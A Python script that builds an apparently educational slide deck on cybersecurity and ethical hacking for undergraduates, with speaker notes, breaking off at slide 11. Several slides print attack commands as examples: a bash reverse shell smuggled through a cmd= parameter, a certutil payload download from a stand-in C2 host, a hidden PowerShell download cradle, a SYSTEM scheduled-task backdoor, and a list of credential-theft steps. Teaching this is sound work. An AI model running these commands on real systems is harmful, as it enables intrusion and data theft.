import os
import sys
from pptx import Presentation
from pptx.util import Inches, Pt
from pptx.dml.color import RGBColor
from pptx.enum.text import PP_ALIGN, MSO_ANCHOR
from pptx.enum.shapes import MSO_SHAPE

def build_presentation():
    prs = Presentation()
    prs.slide_width = Inches(13.333)
    prs.slide_height = Inches(7.5)
    blank_layout = prs.slide_layouts[6]

    # Theme Colors
    BG_DARK = RGBColor(10, 14, 23)        # #0A0E17
    BG_CARD = RGBColor(17, 24, 39)        # #111827
    BG_CODE = RGBColor(5, 8, 15)          # #05080F
    BORDER_CYAN = RGBColor(0, 229, 255)   # #00E5FF
    BORDER_LIME = RGBColor(57, 255, 20)   # #39FF14
    BORDER_RED = RGBColor(255, 51, 102)   # #FF3366
    BORDER_AMBER = RGBColor(255, 170, 0)  # #FFAA00
    
    TEXT_WHITE = RGBColor(240, 246, 252)
    TEXT_MUTED = RGBColor(148, 163, 184)
    TEXT_CYAN = RGBColor(0, 229, 255)
    TEXT_LIME = RGBColor(57, 255, 20)
    TEXT_RED = RGBColor(255, 80, 110)
    TEXT_AMBER = RGBColor(255, 185, 45)

    def add_bg(slide):
        bg = slide.shapes.add_shape(MSO_SHAPE.RECTANGLE, 0, 0, Inches(13.333), Inches(7.5))
        bg.fill.solid()
        bg.fill.fore_color.rgb = BG_DARK
        bg.line.fill.background()
        return bg

    def add_header(slide, tag_text, title_text, category_color=TEXT_CYAN):
        tag_box = slide.shapes.add_textbox(Inches(0.8), Inches(0.35), Inches(11.733), Inches(0.35))
        tf_tag = tag_box.text_frame
        tf_tag.word_wrap = True
        tf_tag.margin_left = tf_tag.margin_right = tf_tag.margin_top = tf_tag.margin_bottom = 0
        p_tag = tf_tag.paragraphs[0]
        p_tag.text = tag_text.upper()
        p_tag.font.name = "Consolas"
        p_tag.font.size = Pt(11)
        p_tag.font.bold = True
        p_tag.font.color.rgb = category_color

        title_box = slide.shapes.add_textbox(Inches(0.8), Inches(0.7), Inches(11.733), Inches(0.65))
        tf_title = title_box.text_frame
        tf_title.word_wrap = True
        tf_title.margin_left = tf_title.margin_right = tf_title.margin_top = tf_title.margin_bottom = 0
        p_title = tf_title.paragraphs[0]
        p_title.text = title_text
        p_title.font.name = "Segoe UI"
        p_title.font.size = Pt(22)
        p_title.font.bold = True
        p_title.font.color.rgb = TEXT_WHITE

        line = slide.shapes.add_shape(MSO_SHAPE.RECTANGLE, Inches(0.8), Inches(1.4), Inches(11.733), Inches(0.02))
        line.fill.solid()
        line.fill.fore_color.rgb = category_color
        line.line.fill.background()

    def add_card(slide, left, top, width, height, title, items, border_color=BORDER_CYAN, is_code=False, title_color=None):
        card = slide.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, Inches(left), Inches(top), Inches(width), Inches(height))
        card.fill.solid()
        card.fill.fore_color.rgb = BG_CODE if is_code else BG_CARD
        card.line.color.rgb = border_color
        card.line.width = Pt(1.5)

        tf = card.text_frame
        tf.word_wrap = True
        tf.margin_left = tf.margin_right = tf.margin_top = tf.margin_bottom = Inches(0.18)
        
        first = True
        if title:
            p_head = tf.paragraphs[0]
            p_head.text = title
            p_head.font.name = "Consolas" if is_code else "Segoe UI"
            p_head.font.size = Pt(13)
            p_head.font.bold = True
            p_head.font.color.rgb = title_color if title_color else border_color
            p_head.space_after = Pt(6)
            first = False

        for item in items:
            p = tf.add_paragraph() if not first else tf.paragraphs[0]
            first = False
            p.text = item
            p.font.name = "Consolas" if is_code else "Segoe UI"
            p.font.size = Pt(10.5 if is_code else 11)
            p.font.color.rgb = TEXT_LIME if is_code else TEXT_WHITE
            p.space_after = Pt(4)

        return card

    def add_footer_banner(slide, text, accent_color=BORDER_LIME):
        banner = slide.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, Inches(0.8), Inches(6.6), Inches(11.733), Inches(0.55))
        banner.fill.solid()
        banner.fill.fore_color.rgb = BG_CARD
        banner.line.color.rgb = accent_color
        banner.line.width = Pt(1.2)

        tf = banner.text_frame
        tf.word_wrap = True
        tf.margin_left = tf.margin_right = tf.margin_top = tf.margin_bottom = Inches(0.1)
        p = tf.paragraphs[0]
        p.text = text
        p.font.name = "Segoe UI"
        p.font.size = Pt(11)
        p.font.bold = True
        p.font.color.rgb = accent_color
        p.alignment = PP_ALIGN.CENTER

    def add_image_if_exists(slide, img_path, left, top, width, height):
        if os.path.exists(img_path):
            slide.shapes.add_picture(img_path, Inches(left), Inches(top), Inches(width), Inches(height))

    def set_notes(slide, say, simple, analogy, question, transition):
        notes_slide = slide.notes_slide
        tf = notes_slide.notes_text_frame
        tf.text = (
            f"=== 1. WHAT THE SPEAKER SHOULD SAY ===\n{say}\n\n"
            f"=== 2. SIMPLE EXPLANATION ===\n{simple}\n\n"
            f"=== 3. REAL-WORLD ANALOGY ===\n{analogy}\n\n"
            f"=== 4. AUDIENCE QUESTION ===\n{question}\n\n"
            f"=== 5. SUGGESTED TRANSITION ===\n{transition}"
        )

    # -------------------------------------------------------------
    # SLIDE 1: TITLE SLIDE
    # -------------------------------------------------------------
    s1 = prs.slides.add_slide(blank_layout)
    add_bg(s1)
    
    # Title layout
    t_box = s1.shapes.add_textbox(Inches(0.8), Inches(1.2), Inches(11.733), Inches(1.8))
    tf1 = t_box.text_frame
    tf1.word_wrap = True
    p = tf1.paragraphs[0]
    p.text = "YOU ARE HACKED."
    p.font.name = "Segoe UI"
    p.font.size = Pt(54)
    p.font.bold = True
    p.font.color.rgb = TEXT_RED

    p_sub = tf1.add_paragraph()
    p_sub.text = "CYBERSECURITY & ETHICAL HACKING: THINK LIKE A HACKER. DEFEND LIKE AN ENGINEER."
    p_sub.font.name = "Segoe UI"
    p_sub.font.size = Pt(18)
    p_sub.font.bold = True
    p_sub.font.color.rgb = TEXT_CYAN
    p_sub.space_before = Pt(10)

    add_card(s1, 0.8, 3.4, 5.7, 2.8, "[ MISSION BRIEFING ]", [
        "> Audience: 3rd-Year Engineering Undergraduates",
        "> Objective: Deconstruct attack vectors, cyber warfare & defense engineering",
        "> Philosophy: Offense informs defense. Systems break where assumptions fail.",
        "> Modality: Interactive simulations, CTF telemetry & live exploit mechanics"
    ], BORDER_CYAN, False)

    add_card(s1, 6.8, 3.4, 5.7, 2.8, "[ TERMINAL ENVIRONMENT ]", [
        "$ target: global_infrastructure.net",
        "$ offensive_ops: enabled",
        "$ kill_chain_telemetry: active",
        "$ defense_layer: Zero Trust Architecture",
        "$ status: THREAT_DETECTED -> ENGAGE"
    ], BORDER_LIME, True)

    add_footer_banner(s1, "CORE MOTTO: To build unbreachable systems, you must first master the art of tearing them apart.", BORDER_CYAN)

    set_notes(s1,
        say="Good morning engineers. Look at the screen. Four words: YOU ARE HACKED. Today, we are not here to memorize definitions from a syllabus or recite RFC documents. We are going inside the mind of an adversary. We are going to look at cyber warfare, state-sponsored malware, zero-day vulnerabilities, and the engineering principles that stand between total operational collapse and resilient infrastructure.",
        simple="Cybersecurity is not an IT support task; it is an adversarial engineering discipline where systems are tested against intelligent opponents.",
        analogy="Civil engineers study how bridges collapse under stress to design safer bridges. Software and electrical engineers must study how systems get hacked to build resilient digital infrastructure.",
        question="If you walked away from your laptop right now in a public cafe for just 10 minutes, how confident are you that your entire digital life is safe?",
        transition="Let's test that confidence right now with a rapid reality check."
    )

    # -------------------------------------------------------------
    # SLIDE 2: THE 10-MINUTE LAPTOP REALITY CHECK
    # -------------------------------------------------------------
    s2 = prs.slides.add_slide(blank_layout)
    add_bg(s2)
    add_header(s2, "Interactive Act I :: Reality Check", "The 10-Minute Laptop Reality Check: Show of Hands", TEXT_AMBER)

    add_card(s2, 0.8, 1.6, 5.7, 4.8, "[ THE 5 BRUTAL QUESTIONS ]", [
        "1. Who uses the same master password (or variations) across 3+ sites?",
        "2. Who has clicked an email or SMS link without inspecting the full URL?",
        "3. Who believes a commercial Antivirus alone makes them 100% immune?",
        "4. Who thinks hacking requires writing 10,000 lines of complex C code?",
        "5. Who believes your phone or laptop would immediately alert you if compromised?"
    ], BORDER_AMBER, False)

    add_card(s2, 6.8, 1.6, 5.7, 4.8, "[ ADVERSARIAL TELEMETRY (10 MIN WINDOW) ]", [
        "[+] Extract plaintext Chrome/Edge session tokens from AppData",
        "[+] Dump WiFi plaintext credentials via 'netsh wlan show profile'",
        "[+] Read unencrypted SSH keys from ~/.ssh/id_rsa",
        "[+] Inject persistent reverse shell into PowerShell $PROFILE",
        "[+] Harvest cached browser autofill, credit cards, and OAuth cookies",
        "[!] Total elapsed execution time: 47 seconds via USB Rubber Ducky"
    ], BORDER_RED, True)

    add_footer_banner(s2, "INTERACTION POINT 01: Count raised hands across the lecture hall. Zero shaming. Establish the baseline.", BORDER_AMBER)

    set_notes(s2,
        say="Raise your hands honestly—no judgment here! Question one: Who uses the exact same password or a pattern like 'Name@123' on more than three services? Question two: Who has clicked a link in WhatsApp or an email without checking the domain header? Look around the room. Most hands are up. Here is the engineering reality: If an attacker gets physical access for 47 seconds, or tricks you into running a 2-line PowerShell script, game over.",
        simple="Attackers do not break encryption with brute force math; they bypass it by stealing cached keys, session tokens, and human trust.",
        analogy="Having a reinforced steel front door (AES-256 encryption) is useless if you leave the master key taped under the welcome mat (unprotected browser session cookies).",
        question="Why do you think attackers target session cookies instead of trying to crack your 16-character password?",
        transition="Let's trace an actual attack chain to see how a simple Wi-Fi connection cascades into total domain control."
    )

    # -------------------------------------------------------------
    # SLIDE 3: FROM CAMPUS WI-FI TO ENTERPRISE DOMAIN ADMIN
    # -------------------------------------------------------------
    s3 = prs.slides.add_slide(blank_layout)
    add_bg(s3)
    add_header(s3, "Offensive Chain :: Scenario Walkthrough", "The Fictional Breach: Campus Wi-Fi to Global Domain Admin", TEXT_RED)

    add_card(s3, 0.8, 1.6, 3.7, 4.8, "[ INITIAL COMPROMISE ]", [
        "> Step 1: Rogue Access Point / Evil Twin",
        "  Attacker broadcasts 'Campus_Free_HighSpeed'",
        "> Step 2: Captive Portal Cloned",
        "  Victim enters credentials & downloads update",
        "> Step 3: Malicious DLL Sideloading",
        "  Payload executes in memory, evading AV"
    ], BORDER_RED, False)

    add_card(s3, 4.8, 1.6, 3.7, 4.8, "[ LATERAL PIVOT ]", [
        "> Step 4: LSASS Memory Dumping",
        "  Mimikatz extracts NTLM hash of admin account",
        "> Step 5: Subnet Port Scanning",
        "  Discovers unpatched internal ERP database",
        "> Step 6: Kerberoasting Attack",
        "  Requests service tickets for offline hash cracking"
    ], BORDER_AMBER, False)

    add_card(s3, 8.8, 1.6, 3.7, 4.8, "[ TOTAL DOMAIN CONTROL ]", [
        "> Step 7: Domain Controller Takeover",
        "  Forges Golden Ticket (Kerberos TGT)",
        "> Step 8: Persistence & Shadow Copies",
        "  Deletes volume shadow copies & deploys ransomware",
        "> Step 9: Mass Exfiltration",
        "  Exfiltrates 100,000 student records via DNS tunnel"
    ], BORDER_CYAN, False)

    add_footer_banner(s3, "ENGINEERING PRINCIPLE: Security is a weakest-link chain. One compromised workstation can bring down the entire enterprise.", BORDER_RED)

    set_notes(s3,
        say="Follow this chain carefully. It starts with an unsuspecting student connecting to a cloned Wi-Fi access point in the campus cafeteria. Within 4 minutes, the attacker captures an NTLM credential hash from Windows LSASS memory. They pivot across the internal subnet, locate the Active Directory Domain Controller, forge a Kerberos Golden Ticket, and suddenly own the entire enterprise infrastructure. That is lateral movement in action.",
        simple="Breaches rarely happen in one giant explosion; they are a series of small, unmonitored privileges chained together.",
        analogy="A burglar doesn't blow up the bank vault; they pick a rusty side-window lock, steal the janitor's key ring, and walk into the master security room.",
        question="At which step could the defense team have severed this chain before the Domain Controller was touched?",
        transition="To understand how to stop this, we must first master the fundamental engineering pillars of cybersecurity."
    )

    # -------------------------------------------------------------
    # SLIDE 4: CYBERSECURITY IN ENGINEERING TERMS
    # -------------------------------------------------------------
    s4 = prs.slides.add_slide(blank_layout)
    add_bg(s4)
    add_header(s4, "Engineering Foundations :: The Core Model", "What is Cybersecurity? The CIA Triad & The 6 Pillars", TEXT_CYAN)

    add_card(s4, 0.8, 1.6, 3.7, 2.3, "[ CONFIDENTIALITY ]", [
        "> Definition: Unauthorized access prevention",
        "> Relatable Example: WhatsApp End-to-End Encryption",
        "> Failure Mode: Data breach, credential leaks",
        "> Defense: AES-GCM, TLS 1.3, Zero Knowledge"
    ], BORDER_CYAN, False)

    add_card(s4, 4.8, 1.6, 3.7, 2.3, "[ INTEGRITY ]", [
        "> Definition: Unauthorized alteration prevention",
        "> Relatable Example: Exam Results & Grade Database",
        "> Failure Mode: SQL injection altering GPAs",
        "> Defense: Cryptographic Hashes (SHA-256), HMAC"
    ], BORDER_LIME, False)

    add_card(s4, 8.8, 1.6, 3.7, 2.3, "[ AVAILABILITY ]", [
        "> Definition: Authorized access assurance",
        "> Relatable Example: College ERP during course registration",
        "> Failure Mode: SYN flood DDoS crashing server",
        "> Defense: Anycast, CDN, Rate Limiting, Redundancy"
    ], BORDER_AMBER, False)

    add_card(s4, 0.8, 4.1, 3.7, 2.3, "[ AUTHENTICATION ]", [
        "> 'Who are you really?'",
        "> Mechanism: Passwords, FIDO2 WebAuthn, Biometrics",
        "> Threat: Credential stuffing, Session hijacking"
    ], BORDER_CYAN, False)

    add_card(s4, 4.8, 4.1, 3.7, 2.3, "[ AUTHORIZATION ]", [
        "> 'What are you permitted to do?'",
        "> Mechanism: Role-Based Access Control (RBAC), ABAC",
        "> Threat: IDOR, Broken Object Level Auth (BOLA)"
    ], BORDER_LIME, False)

    add_card(s4, 8.8, 4.1, 3.7, 2.3, "[ NON-REPUDIATION ]", [
        "> 'You cannot deny this action occurred'",
        "> Mechanism: Digital signatures, Immutable audit logs",
        "> Threat: Log tampering, Timestamp manipulation"
    ], BORDER_RED, False)

    add_footer_banner(s4, "THE ENGINEERING TRIAD: Confidentiality, Integrity, and Availability are trade-offs. Perfect security with zero usability is useless.", BORDER_CYAN)

    set_notes(s4,
        say="Let's formalize cybersecurity in engineering terms. It is defined by the CIA Triad plus Authentication, Authorization, and Non-repudiation. Confidentiality means only authorized eyes see data—like WhatsApp end-to-end encryption. Integrity means nobody tampered with the data in transit or in the database—if someone alters the semester grade sheet, integrity has failed. Availability means the service works when needed—like the college registration portal during enrollment rush.",
        simple="Cybersecurity is the discipline of guaranteeing that data and computation remain private, accurate, and accessible, even against an active adversary.",
        analogy="A bank vault: Confidentiality is the thick steel wall. Integrity is the tamper-evident seal on safe deposit boxes. Availability is the bank opening during business hours.",
        question="Can you name a scenario where 100% Confidentiality destroys Availability?",
        transition="Now, let's dismantle the popular media myth of what a hacker actually is."
    )

    # -------------------------------------------------------------
    # SLIDE 5: THE THREAT LANDSCAPE: HATS & APTS
    # -------------------------------------------------------------
    s5 = prs.slides.add_slide(blank_layout)
    add_bg(s5)
    add_header(s5, "Threat Actors :: Taxonomy", "The Hacker Taxonomy: Script Kiddies to Nation-State APTs", TEXT_RED)

    add_card(s5, 0.8, 1.6, 3.7, 4.8, "[ ADVERSARY TIERS ]", [
        "1. Script Kiddies (Skids):",
        "   Uses pre-packaged tools without understanding.",
        "2. Hacktivists (e.g. Anonymous):",
        "   Politically or ideologically motivated disruption.",
        "3. Cybercriminals (FIN Groups):",
        "   Financially motivated; ransomware cartels.",
        "4. Nation-State APTs (Advanced Persistent Threats):",
        "   Military intelligence; multi-million dollar zero-days.",
        "5. Insider Threats:",
        "   Disgruntled employees, contractors with legitimate keys."
    ], BORDER_RED, False)

    add_card(s5, 4.8, 1.6, 3.7, 4.8, "[ DEFENDER & RESEARCHER TIERS ]", [
        "1. White Hat (Ethical Hackers):",
        "   Authorized security testers, bug bounty hunters.",
        "2. Security Researchers:",
        "   Reverse engineers discovering novel CVEs.",
        "3. Blue Team Engineers:",
        "   SOC analysts, detection architects, hardeners.",
        "4. Grey Hat Operators:",
        "   Breaches systems without auth, but discloses ethically.",
        "   (Warning: Still legally liable under cyber laws!)"
    ], BORDER_CYAN, False)

    add_card(s5, 8.8, 1.6, 3.7, 4.8, "[ NOTABLE STATE-SPONSORED APTS ]", [
        "[!] APT28 / Fancy Bear (Russia GRU)",
        "    Specialty: Critical infrastructure, election ops",
        "[!] APT29 / Cozy Bear (Russia SVR)",
        "    Specialty: SolarWinds supply-chain espionage",
        "[!] APT41 / Barium (China MSS)",
        "    Specialty: Dual cyber-espionage & financial heist",
        "[!] Lazarus Group / APT38 (North Korea RGB)",
        "    Specialty: Sony Pictures, Axie Infinity $620M heist",
        "[!] Sandworm Team (Russia Unit 74455)",
        "    Specialty: Industroyer power grid blackouts"
    ], BORDER_AMBER, True)

    add_footer_banner(s5, "KEY DIFFERENTIATION: Hacking is a capability. Ethical hacking is a legal and moral authorization contract.", BORDER_RED)

    set_notes(s5,
        say="In movies, hackers are lone teenagers in dark hoodies typing frantically. In reality, modern cyber threats range from script kiddies running automated DDOS scripts to military cyber units known as APTs—Advanced Persistent Threats. Groups like Sandworm or Cozy Bear operate like defense contractors with multi-million dollar R&D budgets, exploiting undocumented zero-days to conduct geopolitical espionage.",
        simple="The difference between cybercrime and ethical research is not the technical tool—it is authorization, scope, and intent.",
        analogy="A master locksmith can pick any lock. If hired to test your home security, they are an engineer. If they break in at midnight to steal jewelry, they are a criminal.",
        question="Why do nation-state APTs often spend months quietly inside a network without touching or stealing anything immediately?",
        transition="Let's look at the precise differences between testing types in the industry."
    )

    # -------------------------------------------------------------
    # SLIDE 6: HACKING VS ETHICAL HACKING VS RED TEAMING
    # -------------------------------------------------------------
    s6 = prs.slides.add_slide(blank_layout)
    add_bg(s6)
    add_header(s6, "Industry Paradigms :: Operational Scope", "Hacking vs. Penetration Testing vs. Red Teaming", TEXT_LIME)

    add_card(s6, 0.8, 1.6, 3.7, 4.8, "[ VULNERABILITY ASSESSMENT ]", [
        "> Scope: Broad scan of all assets",
        "> Goal: Identify and list known CVEs",
        "> Technique: Automated scanners (Nessus, Qualys)",
        "> Timeframe: 1 - 3 days",
        "> Output: Risk-ranked vulnerability report",
        "> Exploitation: Minimal to None (Scanning only)"
    ], BORDER_CYAN, False)

    add_card(s6, 4.8, 1.6, 3.7, 4.8, "[ PENETRATION TESTING ]", [
        "> Scope: Defined targets (IPs, Web Apps)",
        "> Goal: Prove exploitability of flaws",
        "> Technique: Manual exploit validation, Metasploit, Burp",
        "> Timeframe: 1 - 2 weeks",
        "> Output: Proof-of-Concept & remediation guide",
        "> Goal: 'Can an attacker breach this specific perimeter?'"
    ], BORDER_AMBER, False)

    add_card(s6, 8.8, 1.6, 3.7, 4.8, "[ RED TEAM ENGAGEMENT ]", [
        "> Scope: Entire organization (Tech, Physical, Human)",
        "> Goal: Test Blue Team's detection and response",
        "> Technique: Spear phishing, physical badges, stealth C2",
        "> Timeframe: 1 - 3 months",
        "> Output: Real-time adversary simulation assessment",
        "> Goal: 'Can we achieve the objective without getting caught?'"
    ], BORDER_LIME, False)

    add_footer_banner(s6, "COMPARISON SUMMARY: Vulnerability scan asks 'What is broken?' Pentest asks 'Can I break in?' Red team asks 'Can you stop me?'", BORDER_LIME)

    set_notes(s6,
        say="If you enter the industry, you must know these terms precisely. A Vulnerability Assessment is an inventory scan. A Penetration Test is a time-boxed effort to break a specific web app or network. But Red Teaming is full-spectrum adversary simulation. Red teams don't just test code; they clone employee badges, clone RF keycards, drop poisoned USB drives in parking lots, and simulate nation-state tactics to see if the Blue Team can detect them.",
        simple="Pentesting tests the security of the software; Red Teaming tests the resilience of the entire organization.",
        analogy="A pentest is testing if the bank vault lock can be picked. A red team engagement is testing if someone can sneak in disguised as a guard, bribe the manager, and walk out with money without setting off alarms.",
        question="If you were defending a bank, which exercise would give you the most honest evaluation of your security?",
        transition="Let's now examine how real attacks unfold step-by-step using the unified Cyber Kill Chain."
    )

    # -------------------------------------------------------------
    # SLIDE 7: THE UNIFIED CYBER ATTACK CHAIN
    # -------------------------------------------------------------
    s7 = prs.slides.add_slide(blank_layout)
    add_bg(s7)
    add_header(s7, "Offensive Framework :: 10-Stage Lifecycle", "The Unified Cyber Kill Chain & MITRE ATT&CK Matrix", TEXT_CYAN)

    add_card(s7, 0.8, 1.6, 5.7, 4.8, "[ THE 10 ATTACK STAGES ]", [
        "1. Reconnaissance :: OSINT, DNS mapping, employee profiling",
        "2. Scanning & Enumeration :: Port probing, banner grabbing",
        "3. Initial Access :: Phishing, public exploit, stolen token",
        "4. Exploitation :: Executing payload against vulnerability",
        "5. Privilege Escalation :: User to SYSTEM / root access",
        "6. Persistence :: Registry keys, Cron jobs, backdoor web shells",
        "7. Defense Evasion :: Disabling logs, AMSI bypass, process hollowing",
        "8. Lateral Movement :: Pass-the-Hash, SMB pivoting, SSH hopping",
        "9. Data Exfiltration :: Encrypted C2 channels, DNS tunneling",
        "10. Impact / Covering Tracks :: Ransomware, log scrubbing"
    ], BORDER_CYAN, False)

    add_card(s7, 6.8, 1.6, 5.7, 4.8, "[ MITRE ATT&CK PERSPECTIVE ]", [
        "[+] Standardized taxonomy of 600+ adversary techniques",
        "[+] Used by global SOCs to map detection coverage",
        "",
        "Tactics Matrix Overview:",
        "  [TA0043] Reconnaissance    -> [TA0001] Initial Access",
        "  [TA0002] Execution         -> [TA0003] Persistence",
        "  [TA0004] Privilege Escalation -> [TA0005] Defense Evasion",
        "  [TA0006] Credential Access -> [TA0007] Discovery",
        "  [TA0008] Lateral Movement  -> [TA0009] Collection",
        "  [TA0011] Command & Control -> [TA0010] Exfiltration",
        "  [TA0040] Impact"
    ], BORDER_LIME, True)

    add_footer_banner(s7, "CORE DEFENSE DOCTRINE: The defender only needs to break ONE link in this 10-stage chain to prevent catastrophic failure.", BORDER_CYAN)

    set_notes(s7,
        say="This is the MITRE ATT&CK and Lockheed Martin Kill Chain framework. Every major cyber attack in history—from individual hackers to foreign militaries—follows these stages. Reconnaissance, scanning, initial access, exploitation, privilege escalation, persistence, defense evasion, lateral movement, exfiltration, and impact. Notice the asymmetry: The attacker has to succeed across all stages, but the defender only has to detect and stop them at any one stage to win.",
        simple="An attack is not a single magic button; it is a pipeline of sequential technical milestones.",
        analogy="Think of a heist movie: Gathering floor plans (recon), checking alarm sensors (scanning), picking the lock (initial access), disabling security cameras (defense evasion), and escaping with the vault contents (exfiltration).",
        question="Why is it vastly cheaper for defenders to stop an attack during Stage 1 or 2 than during Stage 8 or 9?",
        transition="Let's dive into Stages 1 and 2: How attackers gather intelligence before touching a single server."
    )

    # -------------------------------------------------------------
    # SLIDE 8: RECONNAISSANCE & ENUMERATION
    # -------------------------------------------------------------
    s8 = prs.slides.add_slide(blank_layout)
    add_bg(s8)
    add_header(s8, "Kill Chain Phase 1 & 2 :: Intelligence Gathering", "Reconnaissance & Enumeration: Mapping the Attack Surface", TEXT_AMBER)

    add_card(s8, 0.8, 1.6, 5.7, 4.8, "[ PASSIVE OSINT (ZERO TARGET PACKETS) ]", [
        "> Subdomain Enumeration: Sublist3r, Amass, crt.sh",
        "> GitHub Secret Leaks: Searching for AWS keys, DB passwords",
        "> Shodan / Censys: Discovering exposed industrial PLCs & cameras",
        "> Whois & DNS Records: MX, TXT, SPF, CNAME records",
        "> Google Dorking: Finding sensitive exposed files",
        "  Query: site:target.com filetype:env | filetype:sql"
    ], BORDER_AMBER, False)

    add_card(s8, 6.8, 1.6, 5.7, 4.8, "[ ACTIVE SCANNING & ENUMERATION ]", [
        "# Port & Service Fingerprinting via Nmap:",
        "$ nmap -sV -sC -T4 -p- 192.168.1.100",
        "",
        "Discovered Open Ports & Banners:",
        "  PORT   STATE SERVICE VERSION",
        "  22/tcp open  ssh     OpenSSH 7.2p2 (Vulnerable to CVE-2016-6210)",
        "  80/tcp open  http    Apache 2.4.49 (Path Traversal CVE-2021-41773)",
        "  445/tcp open smb     Windows SMBv1 (MS17-010 EternalBlue)",
        "  3389/tcp open rdp   Microsoft Terminal Services",
        "  8080/tcp open http-proxy Jenkins CI (No auth configured)"
    ], BORDER_LIME, True)

    add_footer_banner(s8, "DEFENSE MECHANISM: Attack Surface Management (ASM), closed unused ports, and zero exposed management interfaces.", BORDER_AMBER)

    set_notes(s8,
        say="Reconnaissance is where 80% of an attacker's time is spent. In passive reconnaissance, the attacker never sends a single packet to the target. They query Certificate Transparency logs at crt.sh to find forgotten staging subdomains, search GitHub for API keys accidentally pushed by developers, and query Shodan for open databases. In active scanning, tools like Nmap send crafted TCP packets to identify open ports, service versions, and known vulnerabilities.",
        simple="Recon is gathering intel from public records; Enumeration is knocking on every door and window to see which ones are unlocked.",
        analogy="Scouting a building by looking up architectural blueprints in the public library (passive) versus walking around the perimeter checking each door handle (active).",
        question="Why do organizations frequently leave dev and staging servers exposed to the public internet?",
        transition="Once an open port or vulnerability is found, how does an attacker gain Initial Access?"
    )

    # -------------------------------------------------------------
    # SLIDE 9: INITIAL ACCESS & WEAPONIZED EXPLOITATION
    # -------------------------------------------------------------
    s9 = prs.slides.add_slide(blank_layout)
    add_bg(s9)
    add_header(s9, "Kill Chain Phase 3 & 4 :: Breaching Perimeter", "Initial Access & Weaponized Exploitation: From Flaw to Shell", TEXT_RED)

    add_card(s9, 0.8, 1.6, 5.7, 4.8, "[ INITIAL ACCESS VECTORS ]", [
        "> 1. Weaponized Exploits:",
        "     Targeting unpatched RCE (Remote Code Execution) bugs",
        "> 2. Spear Phishing with Malicious Payloads:",
        "     Macro-enabled documents, ISO/LNK execution files",
        "> 3. Stolen Credentials & Session Cookies:",
        "     Purchased from darknet infostealer logs (RedLine, Lumma)",
        "> 4. Public-Facing Asset Misconfigurations:",
        "     Default admin passwords on VPNs, SSH, or Kubernetes"
    ], BORDER_RED, False)

    add_card(s9, 6.8, 1.6, 5.7, 4.8, "[ REVERSE SHELL EXECUTION ]", [
        "# Attacker sets up listener on C2 Server:",
        "$ nc -lvnp 4444",
        "",
        "# Target executes payload via Command Injection:",
        "GET /query?cmd=bash -i >& /dev/tcp/10.10.14.5/4444 0>&1",
        "",
        "# Listener Output: Interactive Access Achieved!",
        "Connection from 192.168.1.100:52314 accepted.",
        "www-data@target-server:/var/www/html$ whoami",
        "www-data",
        "www-data@target-server:/var/www/html$ uname -a",
        "Linux web-node-01 5.4.0-42-generic x86_64"
    ], BORDER_LIME, True)

    add_footer_banner(s9, "CRITICAL LESSON: Exploitation turns a software logic bug or memory corruption into arbitrary machine instruction execution.", BORDER_RED)

    set_notes(s9,
        say="Initial access is the breakthrough moment. An exploit leverages a flaw—like buffer overflow, deserialization, or unvalidated input—to inject instructions into CPU execution flow. Once executed, the target machine reaches back to the attacker's Command and Control server. This is called a Reverse Shell. Why a reverse shell? Because firewalls block incoming connections, but almost always allow outbound traffic on port 443 or 80!",
        simple="An exploit tricks a program into doing something the original developer never intended, giving the attacker a command prompt.",
        analogy="Tricking an automated robotic mail sorter by sending a package with a label that tells the robot to unlock the master warehouse door.",
        question="Why do firewalls allow outbound traffic so easily compared to inbound traffic?",
        transition="Now that the attacker has a low-privilege shell like 'www-data', what is their next move?"
    )

    # -------------------------------------------------------------
    # SLIDE 10: PRIVILEGE ESCALATION & PERSISTENCE
    # -------------------------------------------------------------
    s10 = prs.slides.add_slide(blank_layout)
    add_bg(s10)
    add_header(s10, "Kill Chain Phase 5 & 6 :: Elevation & Survival", "Privilege Escalation & Persistence: Living Off The Land", TEXT_LIME)

    add_card(s10, 0.8, 1.6, 5.7, 4.8, "[ PRIVILEGE ESCALATION TECHNIQUES ]", [
        "> Linux PrivEsc:",
        "  - SUID binaries misconfigurations (e.g. SUID /usr/bin/find)",
        "  - Sudo privileges without password (`sudo -l`)",
        "  - Kernel Exploits (Dirty Pipe CVE-2022-0847, PwnKit)",
        "  - Cron job script hijacking with write permissions",
        "",
        "> Windows PrivEsc:",
        "  - Unquoted service paths & insecure service permissions",
        "  - Token Impersonation (SeImpersonatePrivilege -> JuicyPotato)",
        "  - DLL Hijacking & AlwaysInstallElevated registry keys"
    ], BORDER_CYAN, False)

    add_card(s10, 6.8, 1.6, 5.7, 4.8, "[ LIVING OFF THE LAND (LOLBINS) ]", [
        "# Adversaries use native Windows/Linux tools to evade AV:",
        "",
        "# Using certutil to download malware without browser:",
        "$ certutil.exe -urlcache -split -f http://c2.net/payload.exe",
        "",
        "# Using PowerShell to execute in-memory (No file on disk):",
        "$ powershell -nop -w hidden -c \"IEX(New-Object Net.WebClient)...\"",
        "",
        "# Creating persistent Scheduled Task:",
        "$ schtasks /create /tn \"SystemUpdate\" /tr \"C:\\temp\\backdoor.exe\" /sc onstart /ru SYSTEM"
    ], BORDER_LIME, True)

    add_footer_banner(s10, "DEFENSE PRINCIPLE: Principle of Least Privilege (PoLP), AppLocker, script block logging, and EDR behavioral monitoring.", BORDER_LIME)

    set_notes(s10,
        say="Once inside, you are usually a restricted service account like 'www-data' or a standard user. You cannot dump password hashes or alter system files without root or SYSTEM privileges. Attackers look for misconfigured permissions, SUID binaries, or unquoted service paths. Furthermore, sophisticated hackers don't bring new tools—they use LOLBins, or Living Off the Land Binaries. They use built-in Windows tools like certutil, bitsadmin, and powershell so traditional antivirus doesn't flag them as malware.",
        simple="Privilege escalation means climbing the ladder from guest to administrator; persistence ensures you don't lose access when the computer reboots.",
        analogy="A hotel guest who uses a misplaced master key to access the maintenance control room, then creates an extra employee badge so they can return anytime.",
        question="Why is it harder for antivirus software to detect an attack that uses built-in tools like PowerShell?",
        transition="Once an attacker has root on one machine, how do they conquer the entire corporate network?"
    )

    # -------------------------------------------------------------
    # SLIDE 11: LATERAL MOVEMENT & ACTIVE DIRECTORY DOMINATION
    # -------------------------------------------------------------
    s11 = prs.slides.add_slide(blank_layout)
    add_bg(s11)
    add_header(s11, "Kill Chain Phase 7 & 8 :: Network Spread", "Lateral Movement & Active Directory Domination", TEXT_RED)

